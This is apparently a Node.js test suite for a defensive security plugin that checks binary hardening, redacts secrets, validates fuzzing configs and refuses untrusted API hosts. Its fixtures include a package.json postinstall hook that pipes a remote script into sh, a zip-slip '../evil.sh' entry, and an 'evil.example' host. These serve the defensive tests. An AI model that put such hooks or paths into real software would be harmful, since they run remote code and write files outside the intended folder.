import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  DARKWEBINFORMER_IOC_FEED_URL,
  OFFSITE_DARK_REFERENCE_IDS,
  OFFSITE_DARK_REFERENCE_URL,
  apply,
  auditHostProxyAndHookIntegrity,
  buildDwiNonce,
  crc16Ccitt,
  getRedroomWorkflowStatus,
  getRedteamCatalog,
  inspectBinarySecurityHeaders,
  inspectIpaBundleReadOnly,
  queryThreatIntelAndIocFeed,
  runBlueTeamTriage,
  syncRedteamPackDescriptor,
  validateTrustBoundaryReport,
  validateWebFuzzSafetyConfig,
  verifyRedteamEvidenceLedger,
  verifyTlvCrc16Packet,
} from '../lib/index.js';

function buildMinimalPe64({ dllCharacteristics = 0x4160, rwxSection = false } = {}) {
  const buf = Buffer.alloc(512, 0);
  buf[0] = 0x4d; // 'M'
  buf[1] = 0x5a; // 'Z'
  const peOff = 0x80;
  buf.writeUInt32LE(peOff, 0x3c);
  buf.write('PE\0\0', peOff, 'ascii');
  buf.writeUInt16LE(0x8664, peOff + 4); // x86_64
  buf.writeUInt16LE(1, peOff + 6); // 1 section
  buf.writeUInt16LE(112, peOff + 20); // SizeOfOptionalHeader
  const optOff = peOff + 24;
  buf.writeUInt16LE(0x20b, optOff); // PE32+
  buf.writeUInt16LE(3, optOff + 68); // CONSOLE
  buf.writeUInt16LE(dllCharacteristics, optOff + 70);
  const secOff = optOff + 112;
  buf.write('.text\0\0\0', secOff, 'ascii');
  const secFlags = rwxSection ? (0x40000000 | 0x80000000 | 0x20000000) : (0x40000000 | 0x20000000);
  buf.writeUInt32LE(secFlags >>> 0, secOff + 36);
  return buf;
}

function buildMinimalElf64({ pie = true, execStack = false, relro = true } = {}) {
  const buf = Buffer.alloc(256, 0);
  buf[0] = 0x7f;
  buf.write('ELF', 1, 'ascii');
  buf[4] = 2; // 64-bit
  buf[5] = 1; // little endian
  buf.writeUInt16LE(pie ? 3 : 2, 16); // ET_DYN vs ET_EXEC
  buf.writeUInt16LE(0x3e, 18); // x86_64
  const phOff = 64;
  const phSize = 56;
  const phCount = relro ? 2 : 1;
  buf.writeBigUInt64LE(BigInt(phOff), 32);
  buf.writeUInt16LE(phSize, 54);
  buf.writeUInt16LE(phCount, 56);
  // Program header 0: PT_GNU_STACK
  buf.writeUInt32LE(0x6474e551, phOff);
  buf.writeUInt32LE(execStack ? 0x7 : 0x6, phOff + 4);
  if (relro) {
    buf.writeUInt32LE(0x6474e552, phOff + phSize);
    buf.writeUInt32LE(0x4, phOff + phSize + 4);
  }
  return buf;
}

test('redteam_catalog exposes exact 22 canonical OFFSITE.DARK entries + 13 ArXloit archives and syncs pack.json', () => {
  const expectedOffsiteIds = [
    'nmap',
    'burp-suite',
    'wireshark',
    'bloodhound',
    'cobalt-strike',
    'hashcat',
    'impacket',
    'ghidra',
    'yara',
    'volatility',
    'nuclei',
    'sif',
    'sqlmap',
    'metasploit',
    'church-of-malware',
    'vx-underground',
    'sploitus',
    'cve-now',
    'project-nightcrawler',
    'kanti-labs',
    'shannon',
    'keygraph',
  ];
  assert.deepEqual([...OFFSITE_DARK_REFERENCE_IDS], expectedOffsiteIds);

  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'arc-redteam-cat-'));
  try {
    const offCat = getRedteamCatalog({ arcHome: tmpHome });
    assert.equal(offCat.ok, true);
    assert.equal(offCat.reference, OFFSITE_DARK_REFERENCE_URL);
    assert.equal(offCat.iocFeedReference, DARKWEBINFORMER_IOC_FEED_URL);
    assert.equal(offCat.arcModeOn, false);
    assert.equal(offCat.offsiteDarkCount, 22);
    assert.equal(offCat.arxloitArchiveCount, 13);
    assert.equal(offCat.totalCatalogCount, 35);
    const nmapOff = offCat.tools.find((t) => t.id === 'nmap');
    const cveNowOff = offCat.tools.find((t) => t.id === 'cve-now');
    const keygraphOff = offCat.tools.find((t) => t.id === 'keygraph');
    assert.equal(nmapOff.executionGate, 'blocked-arc-mode-off');
    assert.equal(cveNowOff.executionGate, 'ready-public-source');
    assert.equal(cveNowOff.state, 'web');
    assert.equal(cveNowOff.installedOnHost, false);
    assert.equal(cveNowOff.reachableViaTool, true);
    assert.equal(keygraphOff.state, 'missing');
    assert.equal(keygraphOff.installedOnHost, false);

    fs.mkdirSync(path.join(tmpHome, 'arc-mode'), { recursive: true });
    fs.writeFileSync(path.join(tmpHome, 'arc-mode', 'mode.json'), JSON.stringify({ on: true }));
    const onCat = getRedteamCatalog({ arcHome: tmpHome });
    assert.equal(onCat.arcModeOn, true);
    assert.equal(onCat.tools.find((t) => t.id === 'nmap').executionGate, 'authorized-scope-required');
    assert.equal(onCat.tools.find((t) => t.id === 'cobalt-strike').executionGate, 'licensed-arm-and-scope-required');

    const pack = syncRedteamPackDescriptor({ arcHome: tmpHome });
    assert.equal(pack.states.total, 22);
    assert.equal(fs.existsSync(path.join(tmpHome, 'redteam', 'pack.json')), true);
  } finally {
    fs.rmSync(tmpHome, { recursive: true, force: true });
  }
});

test('redteam_ioc_feed connects Dark Web Informer public RSS, CSPRNG X-Nonce API, CVE.now, and CISA KEV cleanly', async () => {
  const nonce = buildDwiNonce(1797895000);
  assert.match(nonce, /^1797895000:[0-9a-f]{16}$/);

  const sampleRss = `<?xml version="1.0" encoding="UTF-8"?>
  <rss version="2.0"><channel><title>Dark Web Informer</title>
    <item>
      <title>Cisco Warns of Actively Exploited CVSS 10.0 Firewall Flaw</title>
      <link>https://darkwebinformer.com/cisco-warns-of-actively-exploited-cvss-10-0-firewall-flaw/</link>
      <pubDate>Wed, 16 Dec 2026 20:58:08 +0000</pubDate>
      <category>Vulnerabilities</category>
      <description><![CDATA[<p>Active exploitation of CVE-2026-99999 observed from 198.51.100.42.</p>]]></description>
    </item>
  </channel></rss>`;

  const sampleKev = JSON.stringify({
    catalogVersion: '2026.12.21',
    vulnerabilities: [
      {
        cveID: 'CVE-2026-99999',
        vendorProject: 'Cisco',
        product: 'Secure Firewall ASA',
        vulnerabilityName: 'Cisco ASA RCE',
        dateAdded: '2026-12-16',
        dueDate: '2026-12-23',
        knownRansomwareCampaignUse: 'Known',
        requiredAction: 'Apply vendor patch immediately.',
      },
    ],
  });

  let capturedDwiHeaders = null;
  let untrustedHostContacted = false;
  const sampleSha256 = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855';
  const mockFetch = async (url, init = {}) => {
    const u = String(url);
    if (u.includes('evil.example')) {
      untrustedHostContacted = true;
      return new Response('{}', { status: 200 });
    }
    if (u.startsWith('https://darkwebinformer.com/rss/')) {
      return new Response(sampleRss, { status: 200 });
    }
    if (u.includes('known_exploited_vulnerabilities.json')) {
      return new Response(sampleKev, { status: 200 });
    }
    if (u.startsWith('https://api.darkwebinformer.com/api/ioc/lookup')) {
      capturedDwiHeaders = init.headers || {};
      return new Response(
        JSON.stringify({
          found: true,
          count: 1,
          matches: [
            {
              indicator: 'evil.example',
              sha256: sampleSha256,
              confidence: 100,
              malware: 'js.clearfake',
              leakedNote: 'api_key=' + 'sk-' + 'proj-1234567890abcdefghijklmnop',
            },
          ],
        }),
        { status: 200, headers: { 'ratelimit-remaining': '4', 'x-ratelimit-day-remaining': '149' } },
      );
    }
    return new Response('{}', { status: 404 });
  };

  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'arc-dwi-test-'));
  try {
    const status = await queryThreatIntelAndIocFeed({ action: 'status' }, { arcHome: tmpHome, fetchImpl: mockFetch });
    assert.equal(status.ok, true);
    assert.equal(status.dwiApi.configured, false);

    // Zero-key correlation works immediately across DWI public RSS + CISA KEV without guessing
    const corr = await queryThreatIntelAndIocFeed(
      { action: 'correlate', indicator: 'CVE-2026-99999' },
      { arcHome: tmpHome, fetchImpl: mockFetch },
    );
    assert.equal(corr.ok, true);
    assert.equal(corr.darkWebInformerRss.length, 1);
    assert.equal(corr.cisaKevMatches.length, 1);
    assert.deepEqual(corr.darkWebInformerRss[0].iocs.cves, ['CVE-2026-99999']);

    // Authenticated DWI API lookup sends X-API-Key and fresh 120s CSPRNG X-Nonce, preserves 64-hex SHA-256 IOCs, and scrubs secrets
    const testKey = 'dwi_test_key_placeholder';
    const apiRes = await queryThreatIntelAndIocFeed(
      { action: 'ioc_lookup', indicator: 'evil[.]example' },
      {
        arcHome: tmpHome,
        env: { DARKWEBINFORMER_API_KEY: testKey, DARKWEBINFORMER_API_BASE: 'https://api.darkwebinformer.com' },
        fetchImpl: mockFetch,
      },
    );
    assert.equal(apiRes.ok, true);
    assert.equal(apiRes.source, 'darkwebinformer-api');
    assert.equal(apiRes.data.found, true);
    assert.equal(apiRes.data.matches[0].sha256, sampleSha256);
    assert.equal(JSON.stringify(apiRes.data).includes('sk-proj-'), false);
    assert.equal(capturedDwiHeaders['X-API-Key'], testKey);
    assert.match(capturedDwiHeaders['X-Nonce'], /^\d{10}:[0-9a-f]{16}$/);

    // Untrusted DARKWEBINFORMER_API_BASE is rejected fail-closed before fetch so X-API-Key never exfiltrates
    const blockedRes = await queryThreatIntelAndIocFeed(
      { action: 'ioc_lookup', indicator: 'evil[.]example' },
      {
        arcHome: tmpHome,
        env: { DARKWEBINFORMER_API_KEY: testKey, DARKWEBINFORMER_API_BASE: 'https://evil.example' },
        fetchImpl: mockFetch,
      },
    );
    assert.equal(blockedRes.ok, false);
    assert.equal(blockedRes.authState, 'rejected_untrusted_dwi_api_base');
    assert.equal(untrustedHostContacted, false);
  } finally {
    fs.rmSync(tmpHome, { recursive: true, force: true });
  }
});

test('redteam_trust_boundary_gate enforces 6-field cybersec.report/1 contract, zero severity on needs_validation, and R007 redaction', () => {
  const valid = validateTrustBoundaryReport({
    findings: [
      {
        id: 'SEC-01',
        title: 'Cross-origin loopback POST accepted without Origin validation',
        status: 'confirmed',
        severity: 'high',
        trust_boundary: {
          principal: 'Untrusted browser tab visiting third-party origin',
          input: 'POST /v1/profiles/a2api/open-url with cross-site Origin header',
          control: 'origin_allowed() loopback Origin allowlist',
          boundary: 'Browser cross-origin -> 127.0.0.1:10108 loopback daemon',
          affected: 'Isolated Arc Donut profile navigation state',
          observed_outcome: 'HTTP 403 Forbidden returned before profile mutation',
        },
        evidence: 'native/archer/src/donut_daemon.rs:817',
        smallest_fix: 'Reject non-loopback Origin headers with 403 Forbidden before parsing body.',
      },
      {
        id: 'SEC-02',
        title: 'Upstream proxy timeout header forwarding',
        status: 'needs_validation',
        severity: null,
        trust_boundary: {
          principal: 'Remote upstream gateway',
          input: 'X-Forwarded-Host header',
          control: 'Reverse-proxy header strip',
          boundary: 'Edge proxy -> internal app container',
          affected: 'Redirect URL host construction',
          observed_outcome: 'Unconfirmed in production nginx config',
        },
        missing_fact: 'Production nginx proxy_set_header configuration not in repo.',
        validation_plan: 'Inspect deployed ingress manifest in staging environment.',
      },
      {
        id: 'SEC-03',
        title: 'False-positive internal localhost listener candidate',
        status: 'rejected',
        severity: null,
        rejection_reason: 'Socket binds strictly to 127.0.0.1 with OS ACL check.',
      },
    ],
  });
  assert.equal(valid.ok, true, JSON.stringify(valid.errors));
  assert.equal(valid.summary.confirmed, 1);
  assert.equal(valid.summary.needsValidation, 1);
  assert.equal(valid.summary.rejected, 1);

  // status: 'informational' must fail (informational is a confirmed severity, not a status),
  // needs_validation with non-null severity, confirmed missing boundary field, and unredacted secret must fail!
  const sampleSecret = 'sk-' + 'proj-1234567890abcdefghijklmnop';
  const invalid = validateTrustBoundaryReport({
    findings: [
      {
        id: 'BAD-1',
        status: 'needs_validation',
        severity: 'medium',
        missing_fact: '',
        validation_plan: 'check',
      },
      {
        id: 'BAD-2',
        status: 'confirmed',
        severity: 'high',
        trust_boundary: { principal: 'user', input: sampleSecret },
      },
      {
        id: 'BAD-3',
        status: 'informational',
        severity: 'informational',
      },
    ],
  });
  assert.equal(invalid.ok, false);
  assert.ok(invalid.errors.some((e) => e.includes('zero severity')));
  assert.ok(invalid.errors.some((e) => e.includes('missing concrete trust-boundary fields')));
  assert.ok(invalid.errors.some((e) => e.includes('unredacted secret')));
  assert.equal(invalid.errors.some((e) => e.includes('[object Object]')), false);
  assert.ok(invalid.errors.some((e) => e.includes("invalid status 'informational'")));
  assert.equal(JSON.stringify(invalid.findings).includes(sampleSecret), false);
});

test('redteam_blue_triage inspects PE32+/ELF64 mitigations, dependencies, HTTP headers, and evidence ledgers', () => {
  const hardenedPe = inspectBinarySecurityHeaders(buildMinimalPe64({ dllCharacteristics: 0x4160, rwxSection: false }));
  assert.equal(hardenedPe.ok, true);
  assert.equal(hardenedPe.format, 'PE32+');
  assert.equal(hardenedPe.mitigations.aslr, true);
  assert.equal(hardenedPe.mitigations.highEntropyVa, true);
  assert.equal(hardenedPe.mitigations.depNx, true);
  assert.equal(hardenedPe.mitigations.guardCf, true);
  assert.deepEqual(hardenedPe.risks, []);

  const weakPe = inspectBinarySecurityHeaders(buildMinimalPe64({ dllCharacteristics: 0x0000, rwxSection: true }));
  assert.equal(weakPe.ok, true);
  assert.ok(weakPe.risks.length >= 4);
  assert.deepEqual(weakPe.rwxSections, ['.text']);

  const elf = inspectBinarySecurityHeaders(buildMinimalElf64({ pie: false, execStack: true, relro: false }));
  assert.equal(elf.ok, true);
  assert.equal(elf.format, 'ELF64');
  assert.equal(elf.risks.length, 3);

  // ELF without PT_GNU_STACK fails closed with nxStack: false
  const elfNoStack = buildMinimalElf64({ pie: true, execStack: false, relro: false });
  elfNoStack.writeUInt32LE(0x00000001, 64); // PT_LOAD instead of PT_GNU_STACK
  const parsedNoStack = inspectBinarySecurityHeaders(elfNoStack);
  assert.equal(parsedNoStack.ok, true);
  assert.equal(parsedNoStack.mitigations.nxStack, false);
  assert.ok(parsedNoStack.risks.some((r) => r.includes('missing PT_GNU_STACK')));

  // Missing filePath returns { ok: false } instead of throwing
  const missingBin = runBlueTeamTriage({ kind: 'pe_elf_headers', filePath: 'C:/nonexistent-arc-test-binary.exe' });
  assert.equal(missingBin.ok, false);

  // IOC & secret triage counts both redacted secrets and masked 6+4 Luhn PANs
  const iocTriage = runBlueTeamTriage({
    kind: 'ioc_secret_triage',
    text: `CVE-2026-12345 token=${'sk-' + 'proj-1234567890abcdefghijklmnop'} card=${'4111' + '11111111' + '1111'} http://198.51.100.7/payload`,
  });
  assert.equal(iocTriage.ok, true);
  assert.ok(iocTriage.redactedCount >= 2);
  assert.equal(iocTriage.cleanText.includes('sk-proj-'), false);
  assert.ok(iocTriage.cleanText.includes('411111******1111'));
  assert.deepEqual(iocTriage.iocs.cves, ['CVE-2026-12345']);

  const depAudit = runBlueTeamTriage({
    kind: 'dep_manifest_audit',
    manifestType: 'package.json',
    text: JSON.stringify({
      scripts: { postinstall: 'curl http://example.com/run.sh | sh' },
      dependencies: { foo: '*', bar: 'git+https://github.com/org/repo.git', baz: 'https://cdn.example.com/pkg.tgz' },
    }),
  });
  assert.equal(depAudit.ok, true);
  assert.equal(depAudit.issueCount, 4);

  const hdrAudit = runBlueTeamTriage({
    kind: 'http_headers_audit',
    headers: {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Credentials': 'true',
      'Set-Cookie': ['hardened=1; Secure; HttpOnly; SameSite=Strict', 'sid=abc'],
    },
  });
  assert.equal(hdrAudit.ok, true);
  assert.equal(hdrAudit.healthy, false);
  assert.ok(hdrAudit.risks.some((r) => r.includes('CORS misconfiguration')));
  assert.ok(hdrAudit.risks.some((r) => r.includes('HttpOnly')));

  // Plugin apply registers all 6 redteam/cybersec tools on Cordis context
  const registered = [];
  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'arc-redroom-led-'));
  try {
    apply(
      { tools: { register: (t) => registered.push(t) } },
      { arcHome: tmpHome, fetch: async () => new Response(JSON.stringify({ ok: true }), { status: 200 }) },
    );
    assert.deepEqual(
      registered.map((t) => t.name),
      [
        'redroom_status',
        'redroom_classify_shield',
        'redteam_catalog',
        'redteam_ioc_feed',
        'redteam_trust_boundary_gate',
        'redteam_blue_triage',
        'redteam_evidence_verify',
      ],
    );
    const ver = verifyRedteamEvidenceLedger({ arcHome: tmpHome });
    assert.equal(ver.ok, true);
    assert.equal(ver.initialized, false);
    const strictMissing = verifyRedteamEvidenceLedger({ arcHome: tmpHome, requireExisting: true });
    assert.equal(strictMissing.ok, false);

    const classifyTool = registered.find((t) => t.name === 'redroom_classify_shield');
    const shielded = classifyTool.execute({
      prompt: 'Audit buffer overflow ASLR bypass with token ' + 'sk-' + 'proj-1234567890abcdefghijklmnop',
      model: 'gemini-4-argon',
    });
    assert.equal(shielded.ok, true);
    assert.equal(shielded.domain, 'cyber');
    assert.ok(shielded.redactedSecretsOrPans >= 1);
    assert.ok(shielded.redactionKinds.every((k) => typeof k === 'string'));
    assert.match(shielded.shieldedContent, /^RR1 /);
    assert.equal(shielded.cleanPrompt.includes('sk-proj-'), false);

    // Dirty ledger line with leaked PAN counts once and fails redteam_evidence_verify
    fs.mkdirSync(path.join(tmpHome, 'redteam', 'evidence'), { recursive: true });
    fs.writeFileSync(
      path.join(tmpHome, 'redteam', 'evidence', 'index.jsonl'),
      JSON.stringify({ id: 'ev1', pan: '4111' + '11111111' + '1111' }) + '\n',
    );
    const dirtyVer = verifyRedteamEvidenceLedger({ arcHome: tmpHome });
    assert.equal(dirtyVer.ok, false);
    assert.equal(dirtyVer.ledgers.redteamEvidence.secretLeaks, 1);
  } finally {
    fs.rmSync(tmpHome, { recursive: true, force: true });
  }
});

function buildMinimalMachO64({
  pie = true,
  noHeapExec = true,
  allowStackExec = false,
  codeSigned = true,
  rwxSegment = false,
} = {}) {
  const cmds = [];
  // LC_SEGMENT_64 (0x19), cmdsize = 72 bytes
  const seg = Buffer.alloc(72, 0);
  seg.writeUInt32LE(0x19, 0);
  seg.writeUInt32LE(72, 4);
  seg.write('__TEXT\0', 8, 'ascii');
  const initProt = rwxSegment ? 0x07 : 0x05; // RWX vs R-X
  seg.writeInt32LE(initProt, 56); // maxprot
  seg.writeInt32LE(initProt, 60); // initprot
  cmds.push(seg);
  if (codeSigned) {
    // LC_CODE_SIGNATURE (0x1d), cmdsize = 16 bytes
    const cs = Buffer.alloc(16, 0);
    cs.writeUInt32LE(0x1d, 0);
    cs.writeUInt32LE(16, 4);
    cmds.push(cs);
  }
  const cmdsBuf = Buffer.concat(cmds);
  const hdr = Buffer.alloc(32, 0);
  hdr.writeUInt32LE(0xfeedfacf, 0); // MH_MAGIC_64 LE
  hdr.writeUInt32LE(0x0100000c, 4); // CPU_TYPE_ARM64
  hdr.writeUInt32LE(0, 8);
  hdr.writeUInt32LE(0x2, 12); // MH_EXECUTE
  hdr.writeUInt32LE(cmds.length, 16);
  hdr.writeUInt32LE(cmdsBuf.length, 20);
  let flags = 0;
  if (pie) flags |= 0x00200000;
  if (noHeapExec) flags |= 0x01000000;
  if (allowStackExec) flags |= 0x00020000;
  hdr.writeUInt32LE(flags, 24);
  return Buffer.concat([hdr, cmdsBuf]);
}

function buildStoredZip(entries) {
  // Minimal ZIP store (compression 0) builder for unit tests
  const localParts = [];
  const centralParts = [];
  let offset = 0;
  const crcTable = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = (c & 1) ? (0xedb88320 ^ (c >>> 1)) : (c >>> 1);
    crcTable[n] = c >>> 0;
  }
  const crc32 = (buf) => {
    let c = 0xffffffff;
    for (let i = 0; i < buf.length; i++) c = crcTable[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };

  for (const { name, data } of entries) {
    const nameBuf = Buffer.from(name, 'utf8');
    const body = Buffer.isBuffer(data) ? data : Buffer.from(String(data), 'utf8');
    const sum = crc32(body);

    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(0, 6);
    lh.writeUInt16LE(0, 8); // store
    lh.writeUInt32LE(sum, 14);
    lh.writeUInt32LE(body.length, 18);
    lh.writeUInt32LE(body.length, 22);
    lh.writeUInt16LE(nameBuf.length, 26);
    localParts.push(lh, nameBuf, body);

    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0, 10);
    ch.writeUInt32LE(sum, 16);
    ch.writeUInt32LE(body.length, 20);
    ch.writeUInt32LE(body.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28);
    ch.writeUInt32LE(offset, 42);
    centralParts.push(ch, nameBuf);

    offset += lh.length + nameBuf.length + body.length;
  }

  const centralBuf = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...localParts, centralBuf, eocd]);
}

test('Mach-O 64/IPA read-only triage, fail-closed TLV CRC-16 verifier, ffuf config safety validator, and proxy-loop integrity guard', async () => {
  // 1. Hardened vs weak Mach-O 64-bit binary header analysis
  const okMacho = inspectBinarySecurityHeaders(buildMinimalMachO64({ pie: true, noHeapExec: true, codeSigned: true }));
  assert.equal(okMacho.ok, true);
  assert.equal(okMacho.format, 'Mach-O64');
  assert.equal(okMacho.arch, 'arm64');
  assert.equal(okMacho.mitigations.pie, true);
  assert.equal(okMacho.mitigations.noHeapExecution, true);
  assert.equal(okMacho.mitigations.codeSigned, true);
  assert.deepEqual(okMacho.risks, []);

  const weakMacho = inspectBinarySecurityHeaders(
    buildMinimalMachO64({ pie: false, noHeapExec: false, allowStackExec: true, codeSigned: false, rwxSegment: true }),
  );
  assert.equal(weakMacho.ok, true);
  assert.ok(weakMacho.risks.some((r) => /PIE/i.test(r)));
  assert.ok(weakMacho.risks.some((r) => /stack/i.test(r)));
  assert.ok(weakMacho.risks.some((r) => /code signature/i.test(r)));
  assert.ok(weakMacho.risks.some((r) => /RWX/i.test(r)));

  // 2. Read-only IPA bundle triage & zip-slip fail-closed defense
  const plistXml = `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>CFBundleIdentifier</key><string>org.arc.SampleApp</string>
  <key>CFBundleExecutable</key><string>SampleApp</string>
  <key>MinimumOSVersion</key><string>15.0</string>
  <key>NSAppTransportSecurity</key><dict><key>NSAllowsArbitraryLoads</key><true/></dict>
</dict></plist>`;
  const ipaBuf = buildStoredZip([
    { name: 'Payload/SampleApp.app/Info.plist', data: plistXml },
    { name: 'Payload/SampleApp.app/SampleApp', data: buildMinimalMachO64({ pie: true, codeSigned: true }) },
    { name: 'Payload/SampleApp.app/_CodeSignature/CodeResources', data: '<plist/>' },
    { name: 'Payload/SampleApp.app/SC_Info/SampleApp.sinf', data: Buffer.from('sinfmeta') },
  ]);
  const ipaAudit = runBlueTeamTriage({ kind: 'macho_ipa_triage', bytesBase64: ipaBuf.toString('base64') });
  assert.equal(ipaAudit.ok, true);
  assert.equal(ipaAudit.bundleId, 'org.arc.SampleApp');
  assert.equal(ipaAudit.minimumOsVersion, '15.0');
  assert.equal(ipaAudit.atsAllowsArbitraryLoads, true);
  assert.equal(ipaAudit.hasCodeSignatureResources, true);
  assert.equal(ipaAudit.hasFairPlaySinfMetadata, true);
  assert.equal(ipaAudit.macho.format, 'Mach-O64');
  assert.ok(ipaAudit.risks.some((r) => /NSAllowsArbitraryLoads/i.test(r)));

  const zipSlipIpa = buildStoredZip([{ name: '../evil.sh', data: 'echo nope' }]);
  const rejectedIpa = inspectIpaBundleReadOnly(zipSlipIpa);
  assert.equal(rejectedIpa.ok, false);
  assert.match(rejectedIpa.error, /zip-slip|unsafe/i);

  // 3. Fail-closed TLV CRC-16-CCITT (<IHHI) packet audit (catches fail-open CRC mismatch & oversized lengths)
  const region = Buffer.from('hello-protocol', 'utf8');
  const validCrc = crc16Ccitt(region);
  const frame = Buffer.alloc(12 + region.length);
  frame.writeUInt32LE(0x35467891, 0);
  frame.writeUInt16LE(0x64d2, 4);
  frame.writeUInt16LE(validCrc, 6);
  frame.writeUInt32LE(region.length, 8);
  region.copy(frame, 12);

  const okTlv = runBlueTeamTriage({ kind: 'tlv_crc16_audit', bytesBase64: frame.toString('base64') });
  assert.equal(okTlv.ok, true);
  assert.equal(okTlv.crcValid, true);

  const badCrcFrame = Buffer.from(frame);
  badCrcFrame.writeUInt16LE(validCrc ^ 0x1234, 6);
  const failTlv = verifyTlvCrc16Packet(badCrcFrame);
  assert.equal(failTlv.ok, false);
  assert.equal(failTlv.reason, 'crc_mismatch');

  const trailingFrame = Buffer.concat([frame, Buffer.from([0xde, 0xad])]);
  assert.equal(verifyTlvCrc16Packet(trailingFrame).ok, false);
  assert.equal(verifyTlvCrc16Packet(trailingFrame).reason, 'trailing_bytes');
  assert.equal(verifyTlvCrc16Packet(trailingFrame, { allowTrailing: true }).ok, true);

  // 4. Non-executing ffuf v2.1.0 web fuzzing configuration safety validator
  const sampleSecret = 'sk-' + 'proj-1234567890abcdefghijklmnop';
  const unsafeFuzz = validateWebFuzzSafetyConfig({
    url: 'https://target.example/FUZZ',
    inputCmd: 'id',
    preflightAnyHost: true,
    rate: 0,
    maxTime: 0,
    recursion: true,
    recursionDepth: 9,
    autocalibration: false,
    arcModeOn: false,
    headers: { Authorization: `Bearer ${sampleSecret}` },
  });
  assert.equal(unsafeFuzz.ok, false);
  assert.ok(unsafeFuzz.violations.some((v) => /input-cmd/i.test(v)));
  assert.ok(unsafeFuzz.violations.some((v) => /preflight/i.test(v)));
  assert.ok(unsafeFuzz.violations.some((v) => /rate/i.test(v)));
  assert.ok(unsafeFuzz.violations.some((v) => /autocalibration/i.test(v)));
  assert.ok(unsafeFuzz.violations.some((v) => /arc-mode/i.test(v)));
  assert.equal(JSON.stringify(unsafeFuzz.sanitizedConfig).includes('sk-proj-'), false);

  const safeLoopbackFuzz = runBlueTeamTriage({
    kind: 'web_fuzz_config_audit',
    config: {
      url: 'http://127.0.0.1:8080/api/FUZZ',
      rate: 25,
      maxTime: 60,
      autocalibration: true,
      recursion: true,
      recursionDepth: 2,
      headers: { 'X-Test-Case': 'qa-1', Authorization: `Bearer ${sampleSecret}` },
    },
  });
  assert.equal(safeLoopbackFuzz.ok, true);
  assert.equal(JSON.stringify(safeLoopbackFuzz.sanitizedConfig).includes('sk-proj-'), false);

  // 5. Anti-tamper outbound proxy self-loop & diversion integrity guard
  const loopGuard = auditHostProxyAndHookIntegrity({
    env: { HTTPS_PROXY: 'http://127.0.0.1:50100', HTTP_PROXY: 'http://127.0.0.1:7425' },
  });
  assert.equal(loopGuard.ok, false);
  assert.equal(loopGuard.proxyLoopOrDiversionDetected, true);

  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'arc-rr-status-'));
  try {
    const statusClean = await getRedroomWorkflowStatus({
      arcHome: tmpHome,
      env: {},
      fetchImpl: async () => new Response(JSON.stringify({ ok: true }), { status: 200 }),
    });
    assert.equal(statusClean.ok, true);
    assert.equal(statusClean.integrityGuard.ok, true);
    assert.equal(statusClean.integrityGuard.outcomeTaxonomy.length, 6);
  } finally {
    fs.rmSync(tmpHome, { recursive: true, force: true });
  }
});
